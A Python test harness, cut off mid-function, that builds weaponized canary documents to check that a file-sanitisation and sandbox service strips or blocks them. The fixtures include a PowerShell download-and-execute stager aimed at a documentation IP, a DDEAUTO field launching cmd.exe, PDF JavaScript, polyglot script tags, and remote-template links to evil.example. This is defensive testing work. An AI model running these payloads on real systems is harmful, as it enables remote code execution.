#!/usr/bin/env python3
"""
Gantry Real-World CDR & Sandbox Verification Gauntlet
=====================================================

Exercises a live Gantry deployment (HTTP API, RFC 3507 ICAP, and full 5-stage
seccomp-bpf sandboxed triage pipeline) against real-world documents generated
with LibreOffice, openpyxl, and Pillow, weaponized canary files, fail-closed
adversarial edge cases, and optional user-supplied corpora (`--corpus-dir`).

Verifies every rebuilt artifact using INDEPENDENT third-party tools (never
letting Gantry grade its own homework):
  1. Independent security strip verification (zero active threats/metadata)
  2. Structural validity (pdfinfo, soffice --convert-to pdf, openpyxl, Pillow, unzip -t)
  3. Visual fidelity comparison (pdftoppm + Pillow pixel similarity before vs. after)
  4. Pass-2 strict idempotency (re-submitting rebuilt bytes must return `clean`)
  5. Live Linux seccomp-bpf worker resilience (no crashes/OOMs/false SIGSYS)

Usage:
  GANTRY_USER=admin GANTRY_PASSWORD=... python3 scripts/cdr-gauntlet.py \
      --url https://homelab.tail073805.ts.net:8495 \
      --icap-host homelab.tail073805.ts.net --icap-port 1344

  # Also test your own folder of real PDFs / Office docs / images:
  GANTRY_API_KEY=gnt_... python3 scripts/cdr-gauntlet.py \
      --url https://homelab.tail073805.ts.net:8495 \
      --corpus-dir ~/Documents/test-files
"""

from __future__ import annotations

import argparse
import base64
import email.encoders
import email.mime.application
import email.mime.multipart
import email.mime.text
import email.parser
import html.parser
import http.cookiejar
import io
import json
import os
import re
import shutil
import socket
import struct
import subprocess
import sys
import tempfile
import time
import urllib.error
import urllib.parse
import urllib.request
import xml.etree.ElementTree as ET
import zipfile
from dataclasses import dataclass, field
from pathlib import Path
from typing import Callable, Optional

try:
    from PIL import Image, ImageChops, ImageDraw, PngImagePlugin
    HAS_PIL = True
except ImportError:
    HAS_PIL = False

try:
    import openpyxl
    HAS_OPENPYXL = True
except ImportError:
    HAS_OPENPYXL = False

HAS_SOFFICE = shutil.which("soffice") is not None
HAS_PDFINFO = shutil.which("pdfinfo") is not None
HAS_PDFTOPPM = shutil.which("pdftoppm") is not None
HAS_UNZIP = shutil.which("unzip") is not None


# =============================================================================
# HTTP / Auth Client (stdlib only, zero secret printing)
# =============================================================================

class GantryClient:
    def __init__(self, base_url: str, api_key: Optional[str] = None):
        self.base_url = base_url.rstrip("/")
        self.api_key = api_key
        self.cj = http.cookiejar.CookieJar()
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(self.cj))

    def _headers(self, extra: Optional[dict[str, str]] = None) -> dict[str, str]:
        h = {"Accept": "application/json", "Origin": self.base_url}
        if self.api_key:
            h["Authorization"] = f"Bearer {self.api_key}"
        if extra:
            h.update(extra)
        return h

    def request_json(
        self,
        method: str,
        path: str,
        body: Optional[bytes] = None,
        content_type: Optional[str] = None,
        timeout: int = 120,
    ) -> tuple[int, dict]:
        url = f"{self.base_url}{path}"
        headers = self._headers()
        if content_type:
            headers["Content-Type"] = content_type
        req = urllib.request.Request(url, data=body, headers=headers, method=method)
        try:
            with self.opener.open(req, timeout=timeout) as resp:
                raw = resp.read()
                return resp.status, json.loads(raw.decode("utf-8"))
        except urllib.error.HTTPError as e:
            raw = e.read()
            try:
                parsed = json.loads(raw.decode("utf-8"))
            except Exception:
                parsed = {"raw_error": raw.decode("utf-8", errors="replace")[:500]}
            return e.code, parsed

    def login(self, username: str, password: str) -> None:
        payload = json.dumps({"user": username, "password": password}).encode("utf-8")
        status, data = self.request_json("POST", "/api/v4/auth/login", payload, "application/json")
        if status != 200:
            raise RuntimeError(f"Login failed with HTTP {status}: {data.get('api_error_message', data)}")

    def cdr_protect(
        self,
        data: bytes,
        filename: str,
        policy: str = "default",
    ) -> tuple[int, dict, Optional[bytes], float]:
        qs = urllib.parse.urlencode({"policy": policy, "name": filename, "format": "json"})
        t0 = time.monotonic()
        status, resp = self.request_json(
            "POST",
            f"/api/v4/cdr/protect/?{qs}",
            body=data,
            content_type="application/octet-stream",
            timeout=120,
        )
        elapsed_ms = (time.monotonic() - t0) * 1000.0
        api_resp = resp.get("api_response", resp)
        san_b64 = api_resp.get("sanitized_base64")
        san_bytes = base64.b64decode(san_b64) if san_b64 else None
        return status, api_resp, san_bytes, elapsed_ms

    def submit_multipart(self, data: bytes, filename: str, description: str) -> tuple[int, dict]:
        boundary = f"----GantryGauntlet{int(time.time() * 1000)}"
        params_json = json.dumps({"description": description, "generate_alert": False})
        parts = [
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="json"\r\n'
            f"Content-Type: application/json\r\n\r\n"
            f"{params_json}\r\n".encode("utf-8"),
            f"--{boundary}\r\n"
            f'Content-Disposition: form-data; name="bin"; filename="{filename}"\r\n'
            f"Content-Type: application/octet-stream\r\n\r\n".encode("utf-8")
            + data
            + b"\r\n",
            f"--{boundary}--\r\n".encode("utf-8"),
        ]
        body = b"".join(parts)
        return self.request_json(
            "POST",
            "/api/v4/submit/",
            body=body,
            content_type=f"multipart/form-data; boundary={boundary}",
            timeout=120,
        )


# =============================================================================
# Visual & Structural Independent Verifiers
# =============================================================================

def run_cmd(cmd: list[str], timeout: int = 60) -> subprocess.CompletedProcess:
    return subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=timeout)


def soffice_convert(src: Path, target_fmt: str, out_dir: Path) -> Path:
    if not HAS_SOFFICE:
        raise RuntimeError("soffice not installed")
    profile_dir = out_dir / f"lo_profile_{int(time.time() * 1000000)}"
    cmd = [
        "soffice",
        f"-env:UserInstallation=file://{profile_dir}",
        "--headless",
        "--norestore",
        "--nolockcheck",
        "--convert-to",
        target_fmt,
        "--outdir",
        str(out_dir),
        str(src),
    ]
    res = run_cmd(cmd, timeout=60)
    shutil.rmtree(profile_dir, ignore_errors=True)
    if res.returncode != 0:
        raise RuntimeError(
            f"soffice --convert-to {target_fmt} failed ({res.returncode}): "
            f"{res.stderr.decode('utf-8', errors='replace')[:300]}"
        )
    expected = out_dir / f"{src.stem}.{target_fmt.split(':')[0]}"
    if not expected.exists():
        matches = list(out_dir.glob(f"{src.stem}.*"))
        if not matches:
            raise RuntimeError(f"soffice produced no output for {src.name}")
        return matches[0]
    return expected


def pdf_page_count(pdf_path: Path) -> int:
    if not HAS_PDFINFO:
        return -1
    res = run_cmd(["pdfinfo", str(pdf_path)])
    if res.returncode != 0:
        raise RuntimeError(f"pdfinfo failed: {res.stderr.decode('utf-8', errors='replace')[:250]}")
    out = res.stdout.decode("utf-8", errors="replace")
    m = re.search(r"^Pages:\s+(\d+)", out, re.MULTILINE)
    if not m:
        raise RuntimeError("pdfinfo output missing Pages count")
    return int(m.group(1))


def render_pdf_first_page(pdf_path: Path, out_prefix: Path) -> Optional[Path]:
    if not HAS_PDFTOPPM:
        return None
    res = run_cmd(["pdftoppm", "-png", "-r", "120", "-f", "1", "-l", "1", str(pdf_path), str(out_prefix)])
    if res.returncode != 0:
        raise RuntimeError(f"pdftoppm failed: {res.stderr.decode('utf-8', errors='replace')[:250]}")
    candidates = sorted(out_prefix.parent.glob(f"{out_prefix.name}-*.png"))
    return candidates[0] if candidates else None


def image_similarity_pct(img_a_path: Path, img_b_path: Path) -> float:
    if not HAS_PIL:
        return 100.0
    with Image.open(img_a_path) as a, Image.open(img_b_path) as b:
        a_rgb = a.convert("RGB")
        b_rgb = b.convert("RGB")
        if a_rgb.size != b_rgb.size:
            b_rgb = b_rgb.resize(a_rgb.size)
        diff = ImageChops.difference(a_rgb, b_rgb)
        hist = diff.histogram()
        # Average channel distance normalized to 0..100% similarity
        total_pixels = a_rgb.size[0] * a_rgb.size[1] * 3
        if total_pixels == 0:
            return 100.0
        weighted_err = 0
        for ch in range(3):
            offset = ch * 256
            for val in range(256):
                weighted_err += val * hist[offset + val]
        mean_err = weighted_err / (total_pixels * 255.0)
        return max(0.0, (1.0 - mean_err) * 100.0)


def check_zip_valid(data: bytes) -> list[str]:
    with zipfile.ZipFile(io.BytesIO(data), "r") as zf:
        bad = zf.testzip()
        if bad is not None:
            raise AssertionError(f"ZIP CRC error in member: {bad}")
        return zf.namelist()


class ActiveHtmlScanner(html.parser.HTMLParser):
    def __init__(self) -> None:
        super().__init__()
        self.bad_hits: list[str] = []
        self.text_chunks: list[str] = []

    def handle_starttag(self, tag: str, attrs: list[tuple[str, Optional[str]]]) -> None:
        t = tag.lower()
        if t in {"script", "iframe", "object", "embed", "applet", "foreignobject", "animate", "set"}:
            self.bad_hits.append(f"tag:<{t}>")
        for k, v in attrs:
            kl = k.lower()
            vl = (v or "").strip().lower()
            if kl.startswith("on"):
                self.bad_hits.append(f"attr:{kl}")
            if vl.startswith("javascript:") or vl.startswith("vbscript:") or vl.startswith("data:text/html"):
                self.bad_hits.append(f"uri:{kl}={vl[:24]}")

    def handle_data(self, data: str) -> None:
        if data.strip():
            self.text_chunks.append(data.strip())


# =============================================================================
# Real-World & Weaponized Canary File Generators
# =============================================================================

def inject_zip_entries(
    base_zip: bytes,
    extra_entries: dict[str, bytes],
    xml_patches: Optional[dict[str, Callable[[bytes], bytes]]] = None,
) -> bytes:
    out = io.BytesIO()
    with zipfile.ZipFile(io.BytesIO(base_zip), "r") as zin, zipfile.ZipFile(
        out, "w", compression=zipfile.ZIP_DEFLATED
    ) as zout:
        for info in zin.infolist():
            content = zin.read(info.filename)
            if xml_patches and info.filename in xml_patches:
                content = xml_patches[info.filename](content)
            if info.filename not in extra_entries:
                zout.writestr(info.filename, content)
        for name, content in extra_entries.items():
            zout.writestr(name, content)
    return out.getvalue()


def inject_pdf_active_content(base_pdf: bytes) -> bytes:
    """
    Append an incremental PDF update adding an /OpenAction JavaScript trigger,
    /Names /EmbeddedFiles entry, and trailing polyglot bytes to a real LibreOffice PDF.
    """
    # Locate startxref and Root ref from the real PDF
    m_root = re.search(rb"/Root\s+(\d+)\s+(\d+)\s+R", base_pdf)
    m_size = re.search(rb"/Size\s+(\d+)", base_pdf)
    m_xref = re.findall(rb"startxref\s+(\d+)", base_pdf)
    if not (m_root and m_size and m_xref):
        # Fallback: build a clean valid PDF 1.4 with real text + active JS/Launch/EmbeddedFile
        return build_synthetic_weaponized_pdf()

    root_num = int(m_root.group(1))
    root_gen = int(m_root.group(2))
    orig_size = int(m_size.group(1))
    prev_xref = int(m_xref[-1])

    # Find the original Catalog dictionary to preserve /Pages reference
    cat_pat = re.compile(rf"{root_num}\s+{root_gen}\s+obj\s*<<(.*?)>>\s*endobj".encode(), re.DOTALL)
    m_cat = cat_pat.search(base_pdf)
    if not m_cat:
        return build_synthetic_weaponized_pdf()
    orig_cat_inner = m_cat.group(1)

    js_obj_num = orig_size
    new_size = orig_size + 1

    buf = bytearray(base_pdf)
    if not buf.endswith(b"\n"):
        buf.extend(b"\n")

    off_cat = len(buf)
    buf.extend(
        f"{root_num} {root_gen} obj\n<< ".encode()
        + orig_cat_inner.strip()
        + f" /OpenAction {js_obj_num} 0 R >>\nendobj\n".encode()
    )

    off_js = len(buf)
    buf.extend(
        f"{js_obj_num} 0 obj\n<< /Type /Action /S /JavaScript /JS (app.alert('GANTRY_CANARY_JS')) >>\nendobj\n".encode()
    )

    off_xref = len(buf)
    buf.extend(b"xref\n")
    buf.extend(f"{root_num} 1\n{off_cat:010d} 00000 n \n".encode())
    buf.extend(f"{js_obj_num} 1\n{off_js:010d} 00000 n \n".encode())
    buf.extend(
        (
            f"trailer\n<< /Size {new_size} /Root {root_num} {root_gen} R /Prev {prev_xref} >>\n"
            f"startxref\n{off_xref}\n%%EOF\n"
            "<!-- TRAILING_POLYGLOT_CANARY --><script>alert(1)</script>\n"
        ).encode()
    )
    return bytes(buf)


def build_synthetic_weaponized_pdf() -> bytes:
    """Valid ISO 32000-1 PDF with real rendered text + /OpenAction JS + /URI + trailing bytes."""
    content_stream = b"BT /F1 18 Tf 72 720 Td (Gantry Real-World CDR PDF Test Document) Tj ET"
    objects: list[bytes] = [
        b"<< /Type /Catalog /Pages 2 0 R /OpenAction 6 0 R >>",
        b"<< /Type /Pages /Kids [3 0 R] /Count 1 >>",
        b"<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Contents 4 0 R /Resources << /Font << /F1 5 0 R >> >> /Annots [7 0 R] >>",
        f"<< /Length {len(content_stream)} >>\nstream\n".encode() + content_stream + b"\nendstream",
        b"<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica >>",
        b"<< /Type /Action /S /JavaScript /JS (app.alert('GANTRY_CANARY_JS')) >>",
        b"<< /Type /Annot /Subtype /Link /Rect [72 680 260 700] /A << /S /URI /URI (https://evil.example/phish) >> >>",
    ]
    buf = bytearray(b"%PDF-1.4\n%\xe2\xe3\xcf\xd3\n")
    offsets = [0]
    for i, obj in enumerate(objects, start=1):
        offsets.append(len(buf))
        buf.extend(f"{i} 0 obj\n".encode() + obj + b"\nendobj\n")
    xref_off = len(buf)
    buf.extend(f"xref\n0 {len(objects) + 1}\n0000000000 65535 f \n".encode())
    for off in offsets[1:]:
        buf.extend(f"{off:010d} 00000 n \n".encode())
    buf.extend(
        (
            f"trailer\n<< /Size {len(objects) + 1} /Root 1 0 R >>\nstartxref\n{xref_off}\n%%EOF\n"
            "TRAILING_POLYGLOT_CANARY\n"
        ).encode()
    )
    return bytes(buf)


def build_encrypted_pdf() -> bytes:
    return (
        b"%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R >>\nendobj\n"
        b"2 0 obj\n<< /Type /Pages /Kids [] /Count 0 >>\nendobj\n"
        b"3 0 obj\n<< /Filter /Standard /V 2 /R 3 /Length 128 /P -4 /O (01234567890123456789012345678901) /U (01234567890123456789012345678901) >>\nendobj\n"
        b"xref\n0 4\n0000000000 65535 f \n0000000009 00000 n \n0000000058 00000 n \n0000000109 00000 n \n"
        b"trailer\n<< /Size 4 /Root 1 0 R /Encrypt 3 0 R >>\nstartxref\n264\n%%EOF\n"
    )


def make_test_images(tmp: Path) -> dict[str, bytes]:
    imgs: dict[str, bytes] = {}
    if not HAS_PIL:
        return imgs

    # 1. Realistic asymmetric portrait smartphone photo with GPS EXIF + Orientation=6 + camera comment
    # Draw an asymmetric red top-bar + blue left-stripe so orientation baking (240x160 -> 160x240) is verified!
    base = Image.new("RGB", (240, 160), (245, 245, 240))
    draw = ImageDraw.Draw(base)
    draw.rectangle([0, 0, 240, 36], fill=(200, 40, 40))
    draw.rectangle([0, 36, 40, 160], fill=(30, 80, 190))
    draw.ellipse([90, 55, 190, 135], fill=(35, 145, 95))

    exif = Image.Exif()
    exif[271] = "CanaryPhone"        # Make
    exif[272] = "GPS-Leak-Model"     # Model
    exif[274] = 6                    # Orientation = Rotate 90 CW (portrait)
    exif[305] = "EXIF_SOFTWARE_META" # Software
    exif[34853] = {1: "S", 2: (35.0, 16.0, 51.0), 3: "E", 4: (149.0, 7.0, 48.0)}  # GPSInfo
    jpg_buf = io.BytesIO()
    base.save(jpg_buf, format="JPEG", quality=92, exif=exif.tobytes())
    raw_jpg = jpg_buf.getvalue()
    # Benign camera comment (no <script> polyglot) -> should sanitise & bake orientation upright!
    benign_com = b"Captured by CanaryPhone in Canberra"
    benign_com_seg = b"\xff\xfe" + struct.pack(">H", len(benign_com) + 2) + benign_com
    imgs["photo_exif_gps_orient6.jpg"] = raw_jpg[:2] + benign_com_seg + raw_jpg[2:]

    # 1b. JPEG + HTML <script> COM polyglot -> MUST fail closed (SYS-POLYGLOT)!
    script_com = b"<script>alert('JPEG_COM_CANARY')</script>"
    script_com_seg = b"\xff\xfe" + struct.pack(">H", len(script_com) + 2) + script_com
    imgs["jpeg_script_polyglot.jpg"] = raw_jpg[:2] + script_com_seg + raw_jpg[2:]

    # 2. JPEG + appended ZIP polyglot (MUST fail closed Disallowed!)
    zbuf = io.BytesIO()
    with zipfile.ZipFile(zbuf, "w") as zf:
        zf.writestr("hidden.txt", b"polyglot secret")
    imgs["jpeg_zip_polyglot.jpg"] = raw_jpg + zbuf.getvalue()

    # 3. Transparent RGBA PNG with non-script Author/Comment tEXt metadata (should sanitise)
    rgba = Image.new("RGBA", (180, 120), (0, 0, 0, 0))
    d2 = ImageDraw.Draw(rgba)
    d2.rectangle([20, 20, 160, 100], fill=(20, 130, 180, 210))
    pnginfo = PngImagePlugin.PngInfo()
    pnginfo.add_text("Author", "PNG_AUTHOR_METADATA_CANARY")
    png_buf = io.BytesIO()
    rgba.save(png_buf, format="PNG", pnginfo=pnginfo)
    imgs["transparent_meta.png"] = png_buf.getvalue()

    # 3b. PNG + HTML <script> tEXt polyglot -> MUST fail closed (SYS-POLYGLOT)!
    pnginfo_xss = PngImagePlugin.PngInfo()
    pnginfo_xss.add_text("Comment", "<script>alert('PNG_TEXT_CANARY')</script>")
    png_xss_buf = io.BytesIO()
    rgba.save(png_xss_buf, format="PNG", pnginfo=pnginfo_xss)
    imgs["png_script_polyglot.png"] = png_xss_buf.getvalue()

    # 4. Multi-frame animated GIF with comment
    f1 = Image.new("P", (100, 80), 1)
    f2 = Image.new("P", (100, 80), 2)
    gif_buf = io.BytesIO()
    f1.save(gif_buf, format="GIF", save_all=True, append_images=[f2], duration=100, loop=0, comment=b"GIF_COMMENT_CANARY")
    imgs["animated_meta.gif"] = gif_buf.getvalue()

    # 5. BMP & WebP
    bmp_buf = io.BytesIO()
    base.save(bmp_buf, format="BMP")
    imgs["diagram.bmp"] = bmp_buf.getvalue()

    webp_buf = io.BytesIO()
    base.save(webp_buf, format="WEBP", quality=90)
    imgs["banner.webp"] = webp_buf.getvalue()

    return imgs


def build_real_office_files(tmp: Path) -> dict[str, bytes]:
    out: dict[str, bytes] = {}

    # 1. Real Excel workbook via openpyxl (+ weaponized xlsm)
    if HAS_OPENPYXL:
        wb = openpyxl.Workbook()
        ws = wb.active
        ws.title = "Quarterly Budget"
        ws["A1"] = "Department"
        ws["B1"] = "Budget AUD"
        ws["A2"] = "Cyber Security"
        ws["B2"] = 250000
        ws["A3"] = "Cloud Platform"
        ws["B3"] = 180000
        ws["A4"] = "Total"
        ws["B4"] = "=SUM(B2:B3)"
        xlsx_path = tmp / "budget.xlsx"
        wb.save(xlsx_path)
        clean_xlsx = xlsx_path.read_bytes()
        out["real_openpyxl_clean.xlsx"] = clean_xlsx

        # Weaponize with vbaProject.bin, externalLink, and customXml
        def patch_ct(ct: bytes) -> bytes:
            s = ct.decode("utf-8")
            s = s.replace(
                "application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml",
                "application/vnd.ms-excel.sheet.macroEnabled.main+xml",
            )
            if "vbaProject.bin" not in s:
                s = s.replace(
                    "</Types>",
                    '<Override PartName="/xl/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>',
                )
            return s.encode("utf-8")

        out["real_openpyxl_weaponized.xlsm"] = inject_zip_entries(
            clean_xlsx,
            {
                "xl/vbaProject.bin": b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1FAKE_VBA_MACRO_PAYLOAD",
                "xl/externalLinks/externalLink1.xml": b'<?xml version="1.0"?><externalLink xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"/>',
                "customXml/item1.xml": b"<DataMashup>https://evil.example/xl-exfil</DataMashup>",
            },
            xml_patches={"[Content_Types].xml": patch_ct},
        )

    # 2. Real DOCX, ODT, PDF via LibreOffice headless (RTF opens natively in Writer)
    if HAS_SOFFICE:
        src_rtf = tmp / "executive_brief.rtf"
        src_rtf.write_text(
            "{\\rtf1\\ansi\\deff0{\\fonttbl{\\f0 Helvetica;}}"
            "\\fs32\\b Gantry Real-World CDR Verification Brief\\b0\\par\\par"
            "\\fs22 This document validates visual fidelity and structural integrity after pure-Rust CDR rebuild.\\par\\par"
            "Control: Linux seccomp-bpf (Active)\\par"
            "Control: Pass-2 Idempotency (Verified)\\par}",
            encoding="utf-8",
        )
        docx_path = soffice_convert(src_rtf, "docx", tmp)
        clean_docx = docx_path.read_bytes()
        out["real_libreoffice_clean.docx"] = clean_docx

        # Weaponized DOCM: inject vbaProject.bin, remote template rel, OLE object, ActiveX, customXml, DDEAUTO
        def patch_doc_ct(ct: bytes) -> bytes:
            s = ct.decode("utf-8")
            s = s.replace(
                "application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml",
                "application/vnd.ms-word.document.macroEnabled.main+xml",
            )
            if "vbaProject.bin" not in s:
                s = s.replace(
                    "</Types>",
                    '<Override PartName="/word/vbaProject.bin" ContentType="application/vnd.ms-office.vbaProject"/></Types>',
                )
            return s.encode("utf-8")

        def patch_doc_xml(doc_xml: bytes) -> bytes:
            s = doc_xml.decode("utf-8")
            dde_para = (
                '<w:p><w:r><w:fldChar w:fldCharType="begin"/></w:r>'
                '<w:r><w:instrText xml:space="preserve"> DDEAUTO c:\\windows\\system32\\cmd.exe "/k calc.exe" </w:instrText></w:r>'
                '<w:r><w:fldChar w:fldCharType="end"/></w:r></w:p>'
            )
            return s.replace("</w:body>", dde_para + "</w:body>").encode("utf-8")

        out["real_libreoffice_weaponized.docm"] = inject_zip_entries(
            clean_docx,
            {
                "word/vbaProject.bin": b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1FAKE_WORD_VBA_MACRO",
                "word/embeddings/oleObject1.bin": b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1FAKE_OLE_OBJECT",
                "word/activeX/activeX1.xml": b'<?xml version="1.0"?><ax:ocx xmlns:ax="http://schemas.microsoft.com/office/2006/activeX"/>',
                "customXml/item1.xml": b"<DataMashup>https://evil.example/word-exfil</DataMashup>",
                "word/_rels/settings.xml.rels": (
                    b'<?xml version="1.0" encoding="UTF-8"?>'
                    b'<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">'
                    b'<Relationship Id="rId99" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" '
                    b'Target="https://evil.example/template.dotm" TargetMode="External"/>'
                    b"</Relationships>"
                ),
            },
            xml_patches={"[Content_Types].xml": patch_doc_ct, "word/document.xml": patch_doc_xml},
        )

        # Real ODT + weaponized ODT
        odt_path = soffice_convert(docx_path, "odt", tmp)
        clean_odt = odt_path.read_bytes()
        out["real_libreoffice_clean.odt"] = clean_odt
        out["real_libreoffice_weaponized.odt"] = inject_zip_entries(
            clean_odt,
            {
                "Basic/Standard/Module1.xml": b'<?xml version="1.0"?><script:module>MsgBox "CANARY"</script:module>',
                "Configurations2/accelerator/current.xml": b"<accel/>",
            },
        )

        # Real LibreOffice PDF + weaponized incremental PDF
        pdf_path = soffice_convert(docx_path, "pdf", tmp)
        clean_pdf = pdf_path.read_bytes()
        out["real_libreoffice_clean.pdf"] = clean_pdf
        out["real_libreoffice_weaponized.pdf"] = inject_pdf_active_content(clean_pdf)
    else:
        out["real_libreoffice_weaponized.pdf"] = build_synthetic_weaponized_pdf()

    return out


# =============================================================================
# Gauntlet Case Runner
# =============================================================================

@dataclass
class CaseResult:
    name: str
    category: str
    passed: bool
    outcome_p1: str
    outcome_p2: str
    ms_p1: float
    visual_sim: Optional[float] = None
    notes: list[str] = field(default_factory=list)
    errors: list[str] = field(default_factory=list)


def verify_live_icap(host: str, port: int) -> list[CaseResult]:
    results: list[CaseResult] = []

    def send_icap(req: bytes) -> bytes:
        with socket.create_connection((host, port), timeout=15) as s:
            s.sendall(req)
            chunks = []
            while True:
                data = s.recv(65536)
                if not data:
                    break
                chunks.append(data)
            return b"".join(chunks)

    # 1. Clean HTML -> 204
    t0 = time.monotonic()
    body = b"<html><body><p>ICAP clean check</p></body></html>"
    hdr = f"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {len(body)}\r\n\r\n".encode()
    req = (
        f"RESPMOD icap://{host}:{port}/respmod ICAP/1.0\r\nHost: {host}:{port}\r\n"
        f"Allow: 204\r\nConnection: close\r\nEncapsulated: res-hdr=0, res-body={len(hdr)}\r\n\r\n"
    ).encode() + hdr + f"{len(body):x}\r\n".encode() + body + b"\r\n0; ieof\r\n\r\n"
    try:
        resp = send_icap(req)
        ms = (time.monotonic() - t0) * 1000
        ok = resp.startswith(b"ICAP/1.0 204 No Modifications Needed\r\n")
        results.append(CaseResult(
            "icap_respmod_clean_html", "ICAP", ok,
            resp.splitlines()[0].decode("latin1") if resp else "empty", "-", ms,
            errors=[] if ok else [f"Unexpected ICAP response: {resp[:160]!r}"],
        ))
    except Exception as e:
        results.append(CaseResult("icap_respmod_clean_html", "ICAP", False, "error", "-", 0, errors=[str(e)]))

    # 2. Malicious HTML -> 200 OK + <script> stripped
    t0 = time.monotonic()
    evil = b"<html><body><p>Keep me</p><script>alert('ICAP_XSS')</script></body></html>"
    hdr = f"HTTP/1.1 200 OK\r\nContent-Type: text/html\r\nContent-Length: {len(evil)}\r\n\r\n".encode()
    req = (
        f"RESPMOD icap://{host}:{port}/respmod ICAP/1.0\r\nHost: {host}:{port}\r\n"
        f"Allow: 204\r\nConnection: close\r\nEncapsulated: res-hdr=0, res-body={len(hdr)}\r\n\r\n"
    ).encode() + hdr + f"{len(evil):x}\r\n".encode() + evil + b"\r\n0; ieof\r\n\r\n"
    try:
        resp = send_icap(req)
        ms = (time.monotonic() - t0) * 1000
        ok = (
            resp.startswith(b"ICAP/1.0 200 OK\r\n")
            and b"X-Gantry-CDR-Outcome: sanitised" in resp
            and b"Keep me" in resp
            and b"<script" not in resp.lower()
        )
        results.append(CaseResult(
            "icap_respmod_malicious_html", "ICAP", ok,
            "sanitised" if ok else "unexpected", "-", ms,
            errors=[] if ok else [f"Unexpected ICAP response: {resp[:240]!r}"],
        ))
    except Exception as e:
        results.append(CaseResult("icap_respmod_malicious_html", "ICAP", False, "error", "-", 0, errors=[str(e)]))

    # 3. Unsupported text/plain -> fail closed disallowed
    t0 = time.monotonic()
    plain = b"Raw unsupported text payload"
    hdr = f"HTTP/1.1 200 OK\r\nContent-Type: text/plain\r\nContent-Length: {len(plain)}\r\n\r\n".encode()
    req = (
        f"RESPMOD icap://{host}:{port}/respmod ICAP/1.0\r\nHost: {host}:{port}\r\n"
        f"Allow: 204\r\nConnection: close\r\nEncapsulated: res-hdr=0, res-body={len(hdr)}\r\n\r\n"
    ).encode() + hdr + f"{len(plain):x}\r\n".encode() + plain + b"\r\n0; ieof\r\n\r\n"
    try:
        resp = send_icap(req)
        ms = (time.monotonic() - t0) * 1000
        ok = b"X-Gantry-CDR-Outcome: disallowed" in resp and b"403 Forbidden" in resp
        results.append(CaseResult(
            "icap_respmod_unsupported_fail_closed", "ICAP", ok,
            "disallowed" if ok else "unexpected", "-", ms,
            errors=[] if ok else [f"Expected fail-closed disallowed: {resp[:240]!r}"],
        ))
    except Exception as e:
        results.append(CaseResult("icap_respmod_unsupported_fail_closed", "ICAP", False, "error", "-", 0, errors=[str(e)]))

    return results


def verify_live_parser_pipeline(client: GantryClient) -> CaseResult:
    """
    Submit a multi-artifact ZIP through /api/v4/submit/ to exercise all 5 Linux seccomp-bpf
    --parser-worker services (Extract, BinaryInspector, ScriptDocAnalyzer, ProactiveDlp, VulnSbom)
    plus CdrSanitizer on the live server.
    """
    t0 = time.monotonic()
    zbuf = io.BytesIO()
    with zipfile.ZipFile(zbuf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "stager.ps1",
            b"powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand aQBlAHgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADQAMgAvAHAAJwApAA==\n"
            b"$wc = New-Object System.Net.WebClient\nInvoke-Expression ($wc.DownloadString('http://198.51.100.42/p.ps1'))\n",
        )
        zf.writestr(
            "package.json",
            json.dumps({"name": "gauntlet-app", "version": "1.0.0", "dependencies": {"lodash": "4.17.15"}}).encode(),
        )
        zf.writestr(
            "secrets.txt",
            b"AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\nGITHUB_TOKEN=ghp_1234567890abcdefghijklmnopqrstuvwxyz\n",
        )
        # Minimal valid ELF64 header so BinaryInspector exercises goblin under seccomp-bpf
        elf = bytearray(0x100)
        elf[0:4] = b"\x7fELF"
        elf[4] = 2  # 64-bit
        elf[5] = 1  # little-endian
        elf[6] = 1  # EV_CURRENT
        elf[16:18] = struct.pack("<H", 2)   # ET_EXEC
        elf[18:20] = struct.pack("<H", 62)  # EM_X86_64
        elf[20:24] = struct.pack("<I", 1)
        zf.writestr("sample.elf", bytes(elf))

    st, sub_resp = client.submit_multipart(
        zbuf.getvalue(), "gauntlet_seccomp_pipeline.zip", "CDR Gauntlet seccomp parser-worker check"
    )
    if st != 200:
        return CaseResult(
            "live_seccomp_parser_pipeline", "Pipeline", False, f"http_{st}", "-", 0,
            errors=[f"Submit failed: {sub_resp}"],
        )
    sid = sub_resp["api_response"]["sid"]

    # Poll until completed (up to 45s)
    full = {}
    for _ in range(90):
        st_f, full = client.request_json("GET", f"/api/v4/submission/full/{sid}/")
        if st_f == 200:
            sub = full["api_response"]["submission"]
            if sub.get("state") == "completed":
                break
        time.sleep(0.5)

    ms = (time.monotonic() - t0) * 1000.0
    api = full.get("api_response", {})
    sub = api.get("submission", {})
    results_map = api.get("results", {})
    errors_map = api.get("errors", {})

    ran_services = {r.get("service_name") for r in results_map.values() if isinstance(r, dict)}
    required = {"Extract", "ScriptDocAnalyzer", "ProactiveDlp", "VulnSbom", "BinaryInspector", "CdrSanitizer"}
    missing = sorted(required - ran_services)
    errs: list[str] = []
    if sub.get("state") != "completed":
        errs.append(f"Submission did not complete: state={sub.get('state')}")
    if errors_map:
        errs.append(f"Pipeline recorded service errors: {list(errors_map.keys())[:5]}")
    if missing:
